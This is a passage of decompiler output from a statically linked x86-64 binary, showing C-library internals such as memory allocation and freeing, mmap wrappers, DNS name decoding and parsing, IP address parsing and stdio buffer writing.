        local_4c = (byte)(&DAT_0040a5fc)[uVar17 >> 7] + 0x11;
      }
      local_60 = -1L << ((byte)local_4c & 0x3f);
    }
  }
  else {
    if (param_1 != 0) {
      puVar8 = (undefined4 *)FUN_00400b9f();
      *puVar8 = 0xc;
      return (undefined8 *)0x0;
    }
    local_60 = 0xffffffffffffffff;
    local_4c = 0;
    local_58 = 0x20;
  }
  while (uVar12 = DAT_0060b8c0 & local_60, uVar12 != 0) {
    lVar6 = 0;
    if (uVar12 != 0) {
      for (; (uVar12 >> lVar6 & 1) == 0; lVar6 = lVar6 + 1) {
      }
    }
    uVar11 = (uint)lVar6;
    lVar13 = (long)(int)uVar11;
    lVar16 = lVar13 * 0x18;
    piVar2 = (int *)(&DAT_0060b8c8 + lVar16);
    if (DAT_0060bf4c != 0) {
      LOCK();
      iVar5 = *(int *)(&DAT_0060b8c8 + lVar16);
      *(int *)(&DAT_0060b8c8 + lVar16) = 1;
      UNLOCK();
      if (iVar5 != 0) {
        do {
          FUN_0040896b(piVar2,&DAT_0060b8cc + lVar16,1,1);
          LOCK();
          iVar5 = *piVar2;
          *piVar2 = 1;
          UNLOCK();
        } while (iVar5 != 0);
      }
    }
    lVar10 = lVar13 * 0x18;
    puVar15 = *(undefined8 **)(&DAT_0060b8d0 + lVar10);
    if (puVar15 == (undefined8 *)0x0) {
      *(ulong **)(&DAT_0060b8d8 + lVar10) = &DAT_0060b8c0 + lVar13 * 3;
      *(ulong **)(&DAT_0060b8d0 + lVar10) = &DAT_0060b8c0 + lVar13 * 3;
    }
    else if (puVar15 != &DAT_0060b8c0 + lVar13 * 3) {
      if ((int)uVar11 < 0x28) {
LAB_00407356:
        lVar13 = puVar15[3];
        lVar10 = puVar15[2];
        if (lVar13 == lVar10) {
          local_50 = (byte)lVar6;
          LOCK();
          DAT_0060b8c0 = DAT_0060b8c0 &
                         (-2L << (local_50 & 0x3f) | 0xfffffffffffffffeU >> 0x40 - (local_50 & 0x3f)
                         );
          UNLOCK();
          lVar13 = puVar15[3];
          lVar10 = puVar15[2];
        }
        *(long *)(lVar13 + 0x10) = lVar10;
        *(long *)(puVar15[2] + 0x18) = lVar13;
        uVar12 = puVar15[1];
        uVar7 = uVar12 | 1;
        puVar15[1] = uVar7;
        puVar1 = (ulong *)((long)puVar15 + (uVar12 & 0xfffffffffffffffe));
        *puVar1 = *puVar1 | 1;
      }
      else {
        if ((int)uVar11 <= local_4c + 2) {
          if (uVar11 == 0x3f) {
            uVar12 = puVar15[1] & 0xfffffffffffffffe;
            uVar17 = uVar12 - local_58;
            if (0x38000 < uVar17) goto LAB_0040723c;
          }
          goto LAB_00407356;
        }
        uVar12 = puVar15[1] & 0xfffffffffffffffe;
        uVar17 = uVar12 - local_58;
LAB_0040723c:
        uVar7 = (uVar17 >> 5) - 1;
        if (uVar7 < 0x21) goto LAB_00407356;
        if (uVar7 < 0x200) {
          uVar9 = (uint)(byte)(&DAT_0040a5fc)[uVar7 >> 3];
        }
        else {
          uVar9 = 0x3f;
          if (uVar7 < 0x1c01) {
            uVar9 = (byte)(&DAT_0040a5fc)[uVar7 >> 7] + 0x10;
          }
        }
        if (uVar11 != uVar9) goto LAB_00407356;
        uVar7 = puVar15[3];
        uVar3 = puVar15[2];
        puVar1 = (ulong *)((long)puVar15 + local_58);
        puVar1[3] = uVar7;
        puVar1[2] = uVar3;
        *(ulong **)(uVar7 + 0x10) = puVar1;
        *(ulong **)(puVar1[2] + 0x18) = puVar1;
        puVar1[1] = uVar17;
        uVar7 = local_58 | 1;
        *puVar1 = uVar7;
        *(ulong *)((long)puVar15 + uVar12) = uVar17;
        puVar15[1] = uVar7;
      }
      if (*piVar2 != 0) {
        *piVar2 = 0;
        LOCK();
        UNLOCK();
        if (*(int *)(&DAT_0060b8cc + lVar16) != 0) {
          syscall();
        }
        uVar7 = puVar15[1];
      }
      goto LAB_00407303;
    }
    if (*(int *)(&DAT_0060b8c8 + lVar16) != 0) {
      *(undefined4 *)(&DAT_0060b8c8 + lVar16) = 0;
      LOCK();
      UNLOCK();
      if (*(int *)(&DAT_0060b8cc + lVar16) != 0) {
        syscall();
      }
    }
  }
  local_40[0] = local_58 + 0x20;
  if (DAT_0060bf4c != 0) {
    LOCK();
    UNLOCK();
    while (bVar4 = DAT_0060bed0 != 0, DAT_0060bed0 = 1, bVar4) {
      DAT_0060bed0 = 1;
      FUN_0040896b(&DAT_0060bed0,&DAT_0060bed4,1,1);
      LOCK();
      UNLOCK();
    }
  }
  lVar6 = FUN_00408a00(local_40);
  if (lVar6 == 0) {
    if (DAT_0060bed0 != 0) {
      DAT_0060bed0 = 0;
      LOCK();
      UNLOCK();
      if (DAT_0060bed4 != 0) {
        syscall();
      }
    }
  }
  else {
    lVar13 = lVar6;
    if (lVar6 != DAT_0060bed8) {
      local_40[0] = local_40[0] - 0x20;
      lVar13 = lVar6 + 0x20;
      *(undefined8 *)(lVar6 + 0x10) = 1;
    }
    DAT_0060bed8 = lVar13 + local_40[0];
    puVar15 = (undefined8 *)(lVar13 + -0x10);
    *(ulong *)(DAT_0060bed8 + -0x10) = local_40[0] | 1;
    *(undefined8 *)(DAT_0060bed8 + -8) = 1;
    iVar5 = DAT_0060bed0;
    *(ulong *)(lVar13 + -8) = local_40[0] | 1;
    if (iVar5 != 0) {
      DAT_0060bed0 = 0;
      LOCK();
      UNLOCK();
      if (DAT_0060bed4 != 0) {
        syscall();
      }
    }
    if (puVar15 != (undefined8 *)0x0) {
      iVar5 = FUN_00406c50(puVar15);
      if (iVar5 == 0) {
        uVar7 = *(ulong *)(lVar13 + -8);
      }
      else {
        uVar12 = *(ulong *)(lVar13 + -8);
        puVar14 = (undefined8 *)((long)puVar15 - (*(ulong *)(lVar13 + -0x10) & 0xfffffffffffffffe));
        uVar7 = (puVar14[1] & 0xfffffffffffffffe) + uVar12;
        puVar14[1] = uVar7;
        *(ulong *)((long)puVar15 + (uVar12 & 0xfffffffffffffffe)) = uVar7;
        puVar15 = puVar14;
      }
LAB_00407303:
      uVar7 = uVar7 & 0xfffffffffffffffe;
      if (local_58 < uVar7 - 0x10) {
        puVar1 = (ulong *)((long)puVar15 + local_58);
        uVar12 = uVar7 - local_58 | 1;
        *puVar1 = local_58 | 1;
        puVar1[1] = uVar12;
        *(ulong *)((long)puVar15 + uVar7) = uVar12;
        puVar15[1] = local_58 | 1;
        FUN_004077b0(puVar1 + 2);
      }
      return puVar15 + 2;
    }
  }
  return (undefined8 *)0x0;
}


// ---------------------------------------------------------
// Function: FUN_00407520 @ 00407520
// ---------------------------------------------------------

void FUN_00407520(long param_1)

{
  long *plVar1;
  long *plVar2;
  ulong uVar3;
  
  plVar2 = (long *)FUN_00406f00();
  if (((plVar2 != (long *)0x0) && ((*(byte *)(plVar2 + -1) & 1) != 0)) &&
     (uVar3 = param_1 + 7U >> 3, uVar3 != 0)) {
    plVar1 = plVar2 + uVar3;
    do {
      if (*plVar2 != 0) {
        *plVar2 = 0;
      }
      plVar2 = plVar2 + 1;
    } while (plVar1 != plVar2);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_004077b0 @ 004077b0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00407af2) */
/* WARNING: Removing unreachable block (ram,0x004078e0) */
/* WARNING: Removing unreachable block (ram,0x00407b71) */
/* WARNING: Removing unreachable block (ram,0x00407924) */

void FUN_004077b0(long param_1)

{
  int *piVar1;
  long lVar2;
  bool bVar3;
  int iVar4;
  ulong uVar5;
  ulong uVar6;
  long lVar7;
  ulong *puVar8;
  ulong *puVar9;
  ulong uVar10;
  long lVar11;
  long local_48;
  uint local_3c;
  
  if (param_1 == 0) {
    return;
  }
  puVar8 = (ulong *)(param_1 + -0x10);
  uVar10 = *(ulong *)(param_1 + -8);
  if ((uVar10 & 1) == 0) {
    uVar5 = *(ulong *)(param_1 + -0x10);
    if ((uVar5 & 1) == 0) {
      FUN_00407e92((long)puVar8 - uVar5,(uVar10 & 0xfffffffffffffffe) + uVar5);
      return;
    }
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar5 = uVar10 & 0xfffffffffffffffe;
  puVar9 = (ulong *)((long)puVar8 + uVar5);
  if (uVar10 != *puVar9) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  bVar3 = false;
  uVar10 = uVar5;
LAB_00407808:
  uVar6 = *puVar8 & puVar9[1];
  do {
    if ((uVar6 & 1) != 0) {
      puVar8[1] = uVar10 | 1;
      *puVar9 = uVar10 | 1;
      uVar6 = (uVar10 >> 5) - 1;
      if (uVar6 < 0x21) {
        local_3c = (uint)uVar6;
        lVar11 = (long)(int)local_3c;
        local_48 = uVar6 * 0x18;
        lVar7 = local_48 + 8;
      }
      else if (uVar6 < 0x200) {
        local_3c = (uint)(byte)(&DAT_0040a5fc)[uVar6 >> 3];
        lVar11 = (long)(int)local_3c;
        local_48 = (ulong)(byte)(&DAT_0040a5fc)[uVar6 >> 3] * 0x18;
        lVar7 = local_48 + 8;
      }
      else if (uVar6 < 0x1c01) {
        local_3c = (byte)(&DAT_0040a5fc)[uVar6 >> 7] + 0x10;
        lVar11 = (long)(int)local_3c;
        local_48 = lVar11 * 0x18;
        lVar7 = local_48 + 8;
      }
      else {
        lVar7 = 0x5f0;
        local_48 = 0x5e8;
        local_3c = 0x3f;
        lVar11 = 0x3f;
      }
      piVar1 = (int *)((long)&DAT_0060b8c0 + lVar7);
      if (DAT_0060bf4c != 0) {
        LOCK();
        iVar4 = *(int *)((long)&DAT_0060b8c0 + lVar7);
        *(int *)((long)&DAT_0060b8c0 + lVar7) = 1;
        UNLOCK();
        if (iVar4 != 0) {
          do {
            FUN_0040896b(piVar1,lVar7 + 0x60b8c4,1,1);
            LOCK();
            iVar4 = *piVar1;
            *piVar1 = 1;
            UNLOCK();
          } while (iVar4 != 0);
        }
      }
      lVar2 = lVar11 * 0x18;
      if (*(long *)(&DAT_0060b8d0 + lVar2) == 0) {
        *(long *)(&DAT_0060b8d8 + lVar2) = (long)&DAT_0060b8c0 + local_48;
        *(long *)(&DAT_0060b8d0 + lVar2) = (long)&DAT_0060b8c0 + local_48;
      }
      iVar4 = DAT_0060bec8;
      if (DAT_0060bf4c == 0) {
LAB_0040788f:
        uVar6 = *puVar8 & puVar9[1];
        iVar4 = DAT_0060bec8;
      }
      else {
        LOCK();
        DAT_0060bec8 = 1;
        UNLOCK();
        if (iVar4 == 0) goto LAB_0040788f;
        do {
          DAT_0060bec8 = 1;
          FUN_0040896b(&DAT_0060bec8,&DAT_0060becc,1,1);
          iVar4 = DAT_0060bec8;
          LOCK();
          DAT_0060bec8 = 1;
          UNLOCK();
        } while (iVar4 != 0);
        uVar6 = *puVar8 & puVar9[1];
        iVar4 = DAT_0060bec8;
      }
      DAT_0060bec8 = iVar4;
      if ((uVar6 & 1) != 0) {
        if ((DAT_0060b8c0 >> ((ulong)local_3c & 0x3f) & 1) == 0) {
          LOCK();
          DAT_0060b8c0 = DAT_0060b8c0 | 1L << ((byte)local_3c & 0x3f);
          UNLOCK();
        }
        puVar8[1] = uVar10;
        *puVar9 = uVar10;
        if (iVar4 != 0) {
          DAT_0060bec8 = 0;
          LOCK();
          UNLOCK();
          if (DAT_0060becc != 0) {
            syscall();
          }
        }
        puVar8[2] = (long)&DAT_0060b8c0 + local_48;
        puVar8[3] = *(ulong *)(&DAT_0060b8d8 + lVar11 * 0x18);
        *(ulong **)(&DAT_0060b8d8 + local_48) = puVar8;
        *(ulong **)(puVar8[3] + 0x10) = puVar8;
        if (bVar3) {
          uVar10 = (long)puVar8 + 0x101fU & 0xfffffffffffff000;
          FUN_00407d51(uVar10,((ulong)(puVar9 + -4) & 0xfffffffffffff000) - uVar10,4);
        }
        if (*piVar1 == 0) {
          return;
        }
        *piVar1 = 0;
        LOCK();
        UNLOCK();
        if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) == 0) {
          return;
        }
        syscall();
        return;
      }
      if (iVar4 != 0) {
        DAT_0060bec8 = 0;
        LOCK();
        UNLOCK();
        if (DAT_0060becc != 0) {
          syscall();
        }
      }
      if (*piVar1 != 0) {
        *piVar1 = 0;
        LOCK();
        UNLOCK();
        if (*(int *)((long)&DAT_0060b8c0 + lVar7 + 4) != 0) {
          syscall();
        }
      }
    }
    iVar4 = FUN_00406c50(puVar8);
    if (iVar4 != 0) {
      puVar8 = (ulong *)((long)puVar8 - (*puVar8 & 0xfffffffffffffffe));
      uVar6 = puVar8[1] & 0xfffffffffffffffe;
      uVar10 = uVar10 + uVar6;
      if ((0x28000 < uVar5 + uVar6) && (uVar6 < (uVar5 + uVar6 ^ uVar6))) {
        bVar3 = true;
      }
    }
    iVar4 = FUN_00406990(puVar9);
    if (iVar4 == 0) goto LAB_00407808;
    uVar6 = puVar9[1] & 0xfffffffffffffffe;
    uVar10 = uVar10 + uVar6;
    if ((0x28000 < uVar5 + uVar6) && (uVar6 < (uVar5 + uVar6 ^ uVar6))) {
      bVar3 = true;
    }
    puVar9 = (ulong *)((long)puVar9 + uVar6);
    uVar6 = *puVar8 & puVar9[1];
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00407c7c @ 00407c7c
// ---------------------------------------------------------

char FUN_00407c7c(void)

{
  char cVar1;
  unkuint10 in_stack_00000008;
  long local_18;
  ushort uStack_10;
  
  local_18 = (long)in_stack_00000008;
  uStack_10 = (ushort)(in_stack_00000008 >> 0x40);
  if ((in_stack_00000008 & 0x7fff) == 0 && -1 < local_18) {
    return (local_18 != 0) + '\x02';
  }
  cVar1 = '\0';
  if ((local_18 < 0) && (cVar1 = '\x04', (uStack_10 & 0x7fff) == 0x7fff)) {
    cVar1 = (in_stack_00000008 & 0x7fffffffffffffff) == 0;
  }
  return cVar1;
}


// ---------------------------------------------------------
// Function: FUN_00407cc8 @ 00407cc8
// ---------------------------------------------------------

ushort FUN_00407cc8(void)

{
  unkbyte10 in_stack_00000008;
  undefined2 uStack_10;
  
  return (ushort)((unkuint10)in_stack_00000008 >> 0x4f);
}


// ---------------------------------------------------------
// Function: FUN_00407cdc @ 00407cdc
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00407cdc(int *param_1)

{
  longdouble in_stack_00000008;
  undefined2 uStack_10;
  
  uStack_10 = (ushort)((unkuint10)in_stack_00000008 >> 0x40);
  if (((unkuint10)in_stack_00000008 & 0x7fff) == 0) {
    if (in_stack_00000008 == (longdouble)0) {
      *param_1 = 0;
    }
    else {
      FUN_00407cdc();
      *param_1 = *param_1 + -0x78;
    }
  }
  else if ((uStack_10 & 0x7fff) != 0x7fff) {
    *param_1 = (uStack_10 & 0x7fff) - 0x3ffe;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407d51 @ 00407d51
// ---------------------------------------------------------

void FUN_00407d51(undefined8 param_1,undefined8 param_2,int param_3)

{
  syscall();
  FUN_00400d00(0x1c,param_2,(long)param_3);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407d69 @ 00407d69
// ---------------------------------------------------------

void FUN_00407d69(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407d6a @ 00407d6a
// ---------------------------------------------------------

undefined8
FUN_00407d6a(undefined8 param_1,ulong param_2,int param_3,uint param_4,undefined8 param_5,
            ulong param_6)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  if ((param_6 & 0xfff) == 0) {
    if (param_2 < 0x7fffffffffffffff) {
      if ((param_4 & 0x10) != 0) {
        FUN_00407d69();
      }
      syscall();
      uVar2 = FUN_00400d00(9,param_2,(long)param_3);
      return uVar2;
    }
    puVar1 = (undefined4 *)FUN_00400b9f();
    *puVar1 = 0xc;
  }
  else {
    puVar1 = (undefined4 *)FUN_00400b9f();
    *puVar1 = 0x16;
  }
  return 0xffffffffffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00407e92 @ 00407e92
// ---------------------------------------------------------

void FUN_00407e92(undefined8 param_1,undefined8 param_2)

{
  FUN_00407d69();
  syscall();
  FUN_00400d00(0xb,param_2);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407ec1 @ 00407ec1
// ---------------------------------------------------------

void FUN_00407ec1(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 local_10 [2];
  
  local_10[0] = param_2;
  FUN_00408b6f(param_1,local_10,param_3,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407edb @ 00407edb
// ---------------------------------------------------------

undefined1  [16] FUN_00407edb(long param_1,undefined8 param_2,ulong param_3)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined8 uStack_8;
  
  if (param_1 != 0) {
    auVar2._0_8_ = FUN_00408e03(param_1,param_2,0);
    auVar2._8_8_ = uStack_8;
    return auVar2;
  }
  auVar1._8_8_ = 0;
  auVar1._0_8_ = param_3;
  return auVar1 << 0x40;
}


// ---------------------------------------------------------
// Function: FUN_00407ef0 @ 00407ef0
// ---------------------------------------------------------

void FUN_00407ef0(undefined8 param_1,undefined8 param_2,undefined4 param_3,undefined8 param_4)

{
  syscall();
  FUN_00400d00(0x31,param_2,param_3,param_4,0,0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00407f13 @ 00407f13
// ---------------------------------------------------------

int FUN_00407f13(long param_1,byte *param_2,byte *param_3,undefined1 *param_4,int param_5)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  ulong uVar6;
  int iVar7;
  ulong uVar8;
  undefined1 *puVar9;
  undefined1 *puVar10;
  
  iVar3 = (int)param_3;
  if ((param_3 == param_2) || (param_5 < 1)) {
    return -1;
  }
  iVar7 = 0xfe;
  if (param_5 < 0xff) {
    iVar7 = param_5;
  }
  lVar4 = 0;
  iVar2 = -1;
  puVar9 = param_4;
  do {
    if ((long)param_2 - param_1 <= lVar4) {
      return -1;
    }
    bVar1 = *param_3;
    if ((bVar1 & 0xc0) == 0) {
      if (bVar1 == 0) {
        *puVar9 = 0;
        if (iVar2 < 0) {
          return ((int)param_3 + 1) - iVar3;
        }
        return iVar2;
      }
      puVar10 = param_4;
      if (puVar9 != param_4) {
        puVar10 = puVar9 + 1;
        *puVar9 = 0x2e;
      }
      uVar6 = (ulong)*param_3;
      if ((long)param_2 - (long)(param_3 + 1) <= (long)uVar6) {
        return -1;
      }
      if ((long)(param_4 + ((long)iVar7 - (long)puVar10)) <= (long)uVar6) {
        return -1;
      }
      for (uVar8 = 0; uVar6 != uVar8; uVar8 = uVar8 + 1) {
        puVar10[uVar8] = param_3[uVar8 + 1];
      }
      puVar9 = puVar10 + uVar6;
      param_3 = param_3 + 1 + uVar6;
    }
    else {
      if (param_2 == param_3 + 1) {
        return -1;
      }
      if (iVar2 < 0) {
        iVar2 = ((int)param_3 + 2) - iVar3;
      }
      lVar5 = (long)(int)((bVar1 & 0x3f) << 8 | (uint)param_3[1]);
      if ((long)param_2 - param_1 <= lVar5) {
        return -1;
      }
      param_3 = (byte *)(lVar5 + param_1);
    }
    lVar4 = lVar4 + 2;
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0040801b @ 0040801b
// ---------------------------------------------------------

undefined8 FUN_0040801b(long param_1,int param_2,code *param_3,undefined8 param_4)

{
  byte bVar1;
  int iVar2;
  undefined8 uVar3;
  byte *pbVar4;
  ulong uVar5;
  int iVar6;
  long lVar7;
  int iVar8;
  
  if (param_2 < 0xc) {
    return 0xffffffff;
  }
  if ((*(byte *)(param_1 + 3) & 0xf) != 0) {
    return 0;
  }
  pbVar4 = (byte *)(param_1 + 0xc);
  iVar6 = (uint)*(byte *)(param_1 + 4) * 0x100 + (uint)*(byte *)(param_1 + 5);
  iVar8 = (uint)*(byte *)(param_1 + 6) * 0x100 + (uint)*(byte *)(param_1 + 7);
  if ((uint)(iVar6 + iVar8) < 0x41) {
    while (iVar6 = iVar6 + -1, iVar6 != -1) {
      for (; ((long)pbVar4 - param_1 < (long)param_2 && (*pbVar4 - 1 < 0x7f)); pbVar4 = pbVar4 + 1)
      {
      }
      bVar1 = *pbVar4;
      if ((0xc1 < bVar1) ||
         (((bVar1 == 0xc1 && (pbVar4[1] == 0xff)) ||
          ((byte *)(param_1 + -6 + (long)param_2) < pbVar4)))) goto LAB_0040806c;
      pbVar4 = pbVar4 + (ulong)(bVar1 != 0) + 5;
    }
    lVar7 = (long)param_2;
    while (iVar8 = iVar8 + -1, iVar8 != -1) {
      for (; ((long)pbVar4 - param_1 < lVar7 && (*pbVar4 - 1 < 0x7f)); pbVar4 = pbVar4 + 1) {
      }
      bVar1 = *pbVar4;
      if (((0xc1 < bVar1) || ((bVar1 == 0xc1 && (pbVar4[1] == 0xff)))) ||
         ((byte *)(param_1 + -6 + lVar7) < pbVar4)) goto LAB_0040806c;
      uVar5 = (ulong)(bVar1 != 0);
      iVar6 = (uint)pbVar4[uVar5 + 9] * 0x100 + (uint)pbVar4[uVar5 + 10];
      if (((byte *)(param_1 + lVar7) < pbVar4 + (long)iVar6 + uVar5 + 1) ||
         (iVar2 = (*param_3)(param_4,pbVar4[uVar5 + 2],pbVar4 + uVar5 + 0xb,iVar6,param_1),
         iVar2 < 0)) goto LAB_0040806c;
      pbVar4 = pbVar4 + (long)(iVar6 + 10) + uVar5 + 1;
    }
    uVar3 = 0;
  }
  else {
LAB_0040806c:
    uVar3 = 0xffffffff;
  }
  return uVar3;
}


// ---------------------------------------------------------
// Function: FUN_0040819d @ 0040819d
// ---------------------------------------------------------

void FUN_0040819d(void)

{
  syscall();
  FUN_00400d00(0x33);
  return;
}


// ---------------------------------------------------------
// Function: FUN_004081be @ 004081be
// ---------------------------------------------------------

undefined8 FUN_004081be(undefined4 *param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  char *pcVar3;
  ulong uVar4;
  undefined1 *puVar5;
  long lVar6;
  bool bVar7;
  undefined1 local_84 [4];
  char *local_80;
  char local_78;
  byte local_77;
  undefined1 local_68 [64];
  
  iVar1 = FUN_00408f77(param_2,local_84);
  if (iVar1 < 1) {
    pcVar3 = (char *)FUN_00405200(param_2,0x25);
    puVar5 = param_2;
    if ((pcVar3 != (char *)0x0) && (lVar6 = (long)pcVar3 - (long)param_2, lVar6 < 0x40)) {
      puVar5 = local_68;
      FUN_00405953(local_68,param_2,lVar6);
      local_68[lVar6] = 0;
    }
    iVar1 = FUN_00409073(10,puVar5,&local_78);
    if (iVar1 < 1) {
      return 0;
    }
    if (param_3 == 2) {
      return 0xfffffffe;
    }
    FUN_00405953(param_1 + 2,&local_78,0x10);
    *param_1 = 10;
    if (pcVar3 == (char *)0x0) {
      uVar4 = 0;
    }
    else {
      if ((int)pcVar3[1] - 0x30U < 10) {
        uVar4 = FUN_0040506b(pcVar3 + 1,&local_80,10);
      }
      else {
        uVar4 = 0;
        local_80 = pcVar3;
      }
      if (*local_80 == '\0') {
        if (0xffffffff < uVar4) {
          return 0xfffffffe;
        }
      }
      else {
        if (local_78 == -2) {
          bVar7 = (local_77 & 0xc0) == 0x80;
        }
        else {
          if (local_78 != -1) {
            return 0xfffffffe;
          }
          bVar7 = (local_77 & 0xf) == 2;
        }
        if (!bVar7) {
          return 0xfffffffe;
        }
        uVar2 = FUN_00408f17(pcVar3 + 1);
        uVar4 = (ulong)uVar2;
        if (uVar4 == 0) {
          return 0xfffffffe;
        }
      }
    }
    param_1[1] = (int)uVar4;
  }
  else {
    if (param_3 == 10) {
      return 0xfffffffe;
    }
    FUN_00405953(param_1 + 2,local_84,4);
    *param_1 = 2;
    param_1[1] = 0;
  }
  return 1;
}


// ---------------------------------------------------------
// Function: FUN_00408338 @ 00408338
// ---------------------------------------------------------

undefined8 FUN_00408338(long param_1)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  undefined8 uVar4;
  long *in_FS_OFFSET;
  
  iVar2 = *(int *)(*in_FS_OFFSET + 0x38);
  uVar4 = 0;
  if (iVar2 != *(int *)(param_1 + 0x8c)) {
    piVar1 = (int *)(param_1 + 0x8c);
    while( true ) {
      LOCK();
      iVar3 = *piVar1;
      if (iVar3 == 0) {
        *piVar1 = iVar2;
        iVar3 = 0;
      }
      UNLOCK();
      if (iVar3 == 0) break;
      FUN_0040896b(piVar1,param_1 + 0x90,iVar3,1);
    }
    uVar4 = 1;
  }
  return uVar4;
}


// ---------------------------------------------------------
// Function: FUN_0040838c @ 0040838c
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004083c8) */

int FUN_0040838c(long param_1)

{
  int iVar1;
  
  *(undefined4 *)(param_1 + 0x8c) = 0;
  LOCK();
  UNLOCK();
  iVar1 = *(int *)(param_1 + 0x90);
  if (iVar1 != 0) {
    iVar1 = 0xca;
    syscall();
  }
  return iVar1;
}


// ---------------------------------------------------------
// Function: FUN_004083d1 @ 004083d1
// ---------------------------------------------------------

ulong FUN_004083d1(long param_1,byte param_2)

{
  byte *pbVar1;
  int iVar2;
  long lVar3;
  byte local_9;
  
  local_9 = param_2;
  if ((*(long *)(param_1 + 0x20) != 0) || (iVar2 = FUN_00408567(), iVar2 == 0)) {
    pbVar1 = *(byte **)(param_1 + 0x28);
    if ((pbVar1 < *(byte **)(param_1 + 0x20)) && ((uint)local_9 != (int)*(char *)(param_1 + 0x8b)))
    {
      *(byte **)(param_1 + 0x28) = pbVar1 + 1;
      *pbVar1 = local_9;
      return (ulong)local_9;
    }
    lVar3 = (**(code **)(param_1 + 0x48))(param_1,&local_9,1);
    if (lVar3 == 1) {
      return (ulong)local_9;
    }
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0040843b @ 0040843b
// ---------------------------------------------------------

long FUN_0040843b(uint *param_1,undefined8 param_2,long param_3)

{
  long lVar1;
  ulong uVar2;
  long *plVar3;
  ulong uVar4;
  int iVar5;
  long local_58;
  ulong local_50 [4];
  
  iVar5 = 2;
  plVar3 = &local_58;
  local_58 = *(long *)(param_1 + 0xe);
  local_50[0] = *(long *)(param_1 + 10) - local_58;
  uVar4 = local_50[0] + param_3;
  local_50[1] = param_2;
  local_50[2] = param_3;
  while( true ) {
    syscall();
    uVar2 = FUN_00400d00(0x14,plVar3,(long)iVar5);
    if (uVar4 == uVar2) {
      lVar1 = *(long *)(param_1 + 0x16);
      *(long *)(param_1 + 0xe) = lVar1;
      *(long *)(param_1 + 10) = lVar1;
      *(long *)(param_1 + 8) = lVar1 + *(long *)(param_1 + 0x18);
      return param_3;
    }
    if ((long)uVar2 < 0) break;
    uVar4 = uVar4 - uVar2;
    if ((ulong)plVar3[1] < uVar2) {
      uVar2 = uVar2 - plVar3[1];
      plVar3 = plVar3 + 2;
      iVar5 = iVar5 + -1;
    }
    *plVar3 = *plVar3 + uVar2;
    plVar3[1] = plVar3[1] - uVar2;
  }
  *param_1 = *param_1 | 0x20;
  param_1[8] = 0;
  param_1[9] = 0;
  param_1[0xe] = 0;
  param_1[0xf] = 0;
  param_1[10] = 0;
  param_1[0xb] = 0;
  if (iVar5 != 2) {
    return param_3 - plVar3[1];
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00408518 @ 00408518
// ---------------------------------------------------------

void FUN_00408518(byte *param_1,undefined8 param_2,undefined8 param_3)

{
  *(code **)(param_1 + 0x48) = FUN_0040843b;
  if ((*param_1 & 0x40) == 0) {
    syscall();
    param_1[0x8b] = 0xff;
  }
  FUN_0040843b(param_1,param_2,param_3);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00408567 @ 00408567
// ---------------------------------------------------------

undefined8 FUN_00408567(uint *param_1)

{
  long lVar1;
  
  *(byte *)((long)param_1 + 0x8a) =
       *(byte *)((long)param_1 + 0x8a) - 1 | *(byte *)((long)param_1 + 0x8a);
  if ((*param_1 & 8) != 0) {
    *param_1 = *param_1 | 0x20;
    return 0xffffffff;
  }
  lVar1 = *(long *)(param_1 + 0x16);
  param_1[4] = 0;
  param_1[5] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  *(long *)(param_1 + 0xe) = lVar1;
  *(long *)(param_1 + 10) = lVar1;
  *(long *)(param_1 + 8) = lVar1 + *(long *)(param_1 + 0x18);
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004085b3 @ 004085b3
// ---------------------------------------------------------

ulong FUN_004085b3(long param_1)

{
  int iVar1;
  long lVar2;
  byte local_9;
  
  iVar1 = FUN_0040934c();
  if ((iVar1 == 0) && (lVar2 = (**(code **)(param_1 + 0x40))(param_1,&local_9,1), lVar2 == 1)) {
    return (ulong)local_9;
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_004085e9 @ 004085e9
// ---------------------------------------------------------

ulong FUN_004085e9(uint param_1,long param_2)

{
  undefined1 *puVar1;
  int iVar2;
  ulong uVar3;
  uint uVar4;
  
  uVar4 = param_1 & 0xff;
  if ((*(int *)(param_2 + 0x8c) < 0) || (iVar2 = FUN_00408338(param_2), iVar2 == 0)) {
    if ((uVar4 == (int)*(char *)(param_2 + 0x8b)) ||
       (puVar1 = *(undefined1 **)(param_2 + 0x28), *(undefined1 **)(param_2 + 0x20) <= puVar1)) {
      uVar3 = FUN_004083d1(param_2,param_1);
      return uVar3;
    }
    *(undefined1 **)(param_2 + 0x28) = puVar1 + 1;
    *puVar1 = (char)param_1;
  }
  else {
    if (((int)*(char *)(param_2 + 0x8b) == uVar4) ||
       (puVar1 = *(undefined1 **)(param_2 + 0x28), *(undefined1 **)(param_2 + 0x20) <= puVar1)) {
      uVar4 = FUN_004083d1(param_2,param_1);
    }
    else {
      *(undefined1 **)(param_2 + 0x28) = puVar1 + 1;
      *puVar1 = (char)param_1;
    }
    FUN_0040838c(param_2);
  }
  return (ulong)uVar4;
}


// ---------------------------------------------------------
